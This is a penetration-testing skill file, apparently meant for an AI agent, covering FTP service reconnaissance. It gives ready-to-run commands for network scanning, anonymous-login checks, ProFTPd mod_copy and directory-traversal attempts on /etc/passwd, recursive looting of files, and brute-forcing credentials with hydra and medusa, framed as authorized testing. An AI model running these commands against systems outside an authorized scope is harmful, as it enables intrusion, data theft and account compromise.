---
name: ftp-service-recon
description: >
  FTP anonymous login testing, FTP banner grabbing, Nmap FTP scripts (ftp-anon, ftp-bounce,
  ftp-vsftpd-backdoor), directory listing, ProFTPd/vsFTPd version detection.
  Use when discovering and enumerating FTP services.
---

# FTP Service Reconnaissance

## Purpose

Discover, enumerate, and assess File Transfer Protocol (FTP) services on target hosts. FTP
remains common in enterprise environments despite its well-known security weaknesses. This
skill covers service detection, banner analysis, anonymous access testing, vulnerability
identification, and data extraction from FTP servers including ProFTPd, vsFTPd, Pure-FTPd,
and Microsoft IIS FTP.

## Prerequisites

- **Nmap**: With FTP NSE scripts
  - Install: `apt install nmap`
- **ftp** / **lftp**: Command-line FTP clients
  - Install: `apt install ftp lftp`
- **Hydra**: FTP brute-force tool
  - Install: `apt install hydra`
- **Medusa**: Parallel brute-force tool
  - Install: `apt install medusa`
- **Metasploit Framework**: For FTP auxiliary modules
  - Install: `apt install metasploit-framework`
- **wget/curl**: For recursive FTP downloads
- **netcat/ncat**: For raw banner grabbing
- Authorization to test target FTP services

## Core Workflow

### Phase 1 -- FTP Service Discovery

Identify hosts running FTP services across the target environment.

1. Scan for FTP on standard and alternate ports:
   ```bash
   nmap -sV -p 21,990,2121,8021 -oA ftp-discovery TARGET_RANGE
   ```

2. Scan for FTP across all ports on specific hosts:
   ```bash
   nmap -sV -p- --open -oA ftp-allports TARGET_HOST
   ```

3. Fast FTP discovery across large networks with masscan:
   ```bash
   masscan TARGET_RANGE -p 21,990 --rate 10000 -oG ftp-masscan.gnmap
   ```

4. Extract FTP hosts from scan results:
   ```bash
   grep "21/open" ftp-discovery.gnmap | awk '{print $2}' > ftp-hosts.txt
   ```

5. Verify FTP service with banner grab using netcat:
   ```bash
   nc -vn -w 5 TARGET 21
   ```

6. Banner grab multiple hosts:
   ```bash
   while read host; do
     echo -n "$host: "
     echo "QUIT" | nc -vn -w 5 "$host" 21 2>/dev/null | head -1
   done < ftp-hosts.txt > ftp-banners.txt
   ```

### Phase 2 -- Service Enumeration and Banner Analysis

Extract version information and server configuration details.

1. Detailed Nmap service version detection:
   ```bash
   nmap -sV -sC -p 21 --script-args=unsafe=1 -oA ftp-enum TARGET
   ```

2. Run all FTP-related Nmap NSE scripts:
   ```bash
   nmap -p 21 --script "ftp-*" -oA ftp-nse-all TARGET
   ```

3. Test for anonymous FTP access:
   ```bash
   nmap -p 21 --script ftp-anon -oA ftp-anon TARGET
   ```

4. Manual anonymous login test:
   ```bash
   ftp -n TARGET <<EOF
   user anonymous anonymous@test.com
   pwd
   ls -la
   quit
   EOF
   ```

5. Test for FTP bounce attack capability:
   ```bash
   nmap -p 21 --script ftp-bounce TARGET
   ```

6. Enumerate FTP server capabilities with FEAT command:
   ```bash
   echo -e "FEAT\r\nQUIT\r" | nc -w 5 TARGET 21
   ```

7. Check STAT command for server information:
   ```bash
   echo -e "USER anonymous\r\nPASS anonymous@test.com\r\nSTAT\r\nQUIT\r" | nc -w 5 TARGET 21
   ```

8. Check SYST command for OS identification:
   ```bash
   echo -e "USER anonymous\r\nPASS anonymous@test.com\r\nSYST\r\nQUIT\r" | nc -w 5 TARGET 21
   ```

### Phase 3 -- Vulnerability Assessment

Check for known FTP vulnerabilities based on identified version and configuration.

1. Test for vsFTPd 2.3.4 backdoor (CVE-2011-2523):
   ```bash
   nmap -p 21 --script ftp-vsftpd-backdoor TARGET
   ```

2. Test for ProFTPd mod_copy (CVE-2015-3306):
   ```bash
   # mod_copy allows unauthenticated SITE CPFR/CPTO
   echo -e "SITE CPFR /etc/passwd\r\nSITE CPTO /tmp/test_copy\r\nQUIT\r" \
     | nc -w 5 TARGET 21
   ```

3. Test for ProFTPd mod_exec command execution:
   ```bash
   nmap -p 21 --script ftp-proftpd-backdoor TARGET
   ```

4. Check for FTPS (FTP over TLS) support:
   ```bash
   nmap -p 21 --script ssl-enum-ciphers TARGET
   openssl s_client -connect TARGET:21 -starttls ftp
   ```

5. Check for implicit FTPS on port 990:
   ```bash
   openssl s_client -connect TARGET:990
   ```

6. Test FTP server for directory traversal:
   ```bash
   ftp -n TARGET <<EOF
   user anonymous anonymous@test.com
   cd ../../../etc
   ls
   get passwd
   quit
   EOF
   ```

7. Use Metasploit FTP auxiliary modules:
   ```bash
   msfconsole -q -x "
   use auxiliary/scanner/ftp/ftp_version
   set RHOSTS TARGET_RANGE
   run
   use auxiliary/scanner/ftp/anonymous
   set RHOSTS TARGET_RANGE
   run
   exit
   "
   ```

8. Search for known CVEs based on version string:
   ```bash
   # Parse version from banner
   VERSION=$(echo "QUIT" | nc -w 5 TARGET 21 | head -1)
   echo "Detected FTP version: $VERSION"
   # Search exploit-db
   searchsploit "ProFTPd 1.3.5" 2>/dev/null
   searchsploit "vsFTPd 3.0" 2>/dev/null
   ```

### Phase 4 -- Data Extraction

Extract files and intelligence from accessible FTP servers.

1. Recursive directory listing with lftp:
   ```bash
   lftp -u anonymous,anonymous@test.com -e "find; quit" TARGET \
     > ftp-file-listing.txt 2>/dev/null
   ```

2. Download all accessible files recursively:
   ```bash
   wget -r -l 10 --no-passive-ftp ftp://anonymous:anonymous@TARGET/ \
     -P ./ftp-loot/ 2>&1 | tee ftp-download.log
   ```

3. Mirror FTP site with lftp:
   ```bash
   lftp -u anonymous,anonymous@test.com TARGET <<EOF
   mirror --verbose --parallel=3 / ./ftp-mirror/
   quit
   EOF
   ```

4. Search for sensitive files in directory listing:
   ```bash
   grep -iE "\.(conf|config|cfg|ini|bak|backup|sql|db|mdb|key|pem|crt|pfx|p12|env|passwd|shadow|htaccess)" \
     ftp-file-listing.txt > ftp-interesting-files.txt
   ```

5. Check for writable directories:
   ```bash
   lftp -u anonymous,anonymous@test.com TARGET <<EOF
   mkdir /test_write_$$
   rmdir /test_write_$$
   quit
   EOF
   ```

6. Check for PUT capability (file upload):
   ```bash
   echo "test" > /tmp/ftp-write-test.txt
   ftp -n TARGET <<EOF
   user anonymous anonymous@test.com
   put /tmp/ftp-write-test.txt test_write.txt
   delete test_write.txt
   quit
   EOF
   ```

### Phase 5 -- Credential Testing

Test for weak and default FTP credentials (only with authorization).

1. Test common default credentials:
   ```bash
   hydra -L ftp-users.txt -P ftp-passwords.txt ftp://TARGET -t 4 -V
   ```
   Common FTP default accounts:
   - anonymous / anonymous
   - admin / admin
   - ftp / ftp
   - user / user
   - guest / guest

2. Brute-force with Medusa:
   ```bash
   medusa -h TARGET -U users.txt -P passwords.txt -M ftp -t 4 -f
   ```

3. Nmap brute-force script:
   ```bash
   nmap -p 21 --script ftp-brute \
     --script-args "userdb=users.txt,passdb=passwords.txt" TARGET
   ```

4. Test FTP credentials discovered from other sources:
   ```bash
   # Credentials found in exposed config files, databases, etc.
   while IFS=: read user pass; do
     echo -n "$user:$pass - "
     ftp -n TARGET <<EOF 2>&1 | grep -c "230"
   user $user $pass
   quit
   EOF
   done < discovered-creds.txt
   ```

## Quick Reference

| Task                        | Command / Tool                                        |
|-----------------------------|-------------------------------------------------------|
| FTP service discovery       | `nmap -sV -p 21,990 TARGET`                          |
| Banner grab                 | `nc -vn -w 5 TARGET 21`                              |
| Anonymous login test        | `nmap -p 21 --script ftp-anon TARGET`                |
| All FTP NSE scripts         | `nmap -p 21 --script "ftp-*" TARGET`                 |
| vsFTPd backdoor check       | `nmap --script ftp-vsftpd-backdoor TARGET`            |
| FTP bounce check            | `nmap --script ftp-bounce TARGET`                     |
| Recursive listing           | `lftp -e "find; quit" TARGET`                         |
| Recursive download          | `wget -r ftp://anonymous:anon@TARGET/`                |
| Brute force                 | `hydra -L users.txt -P pass.txt ftp://TARGET`        |
| FTPS test                   | `openssl s_client -connect TARGET:21 -starttls ftp`  |

## Constraints

- Brute-force testing may trigger account lockouts; coordinate with the client.
- Anonymous access testing is generally low-risk but still requires authorization.
- FTP credentials are transmitted in cleartext; be aware of network monitoring.
- Large file downloads from FTP may consume significant bandwidth.
- Some FTP servers have connection limits; excessive connections may cause DoS.
- ProFTPd mod_copy testing writes files to the server; confirm scope permits this.
- FTP bounce attacks may affect third-party hosts; test only against in-scope targets.
- FTPS (implicit on 990, explicit STARTTLS on 21) requires different connection methods.
- Passive mode FTP may use random high ports; adjust firewall rules if needed.
- Document all successful authentications and file access for the engagement report.
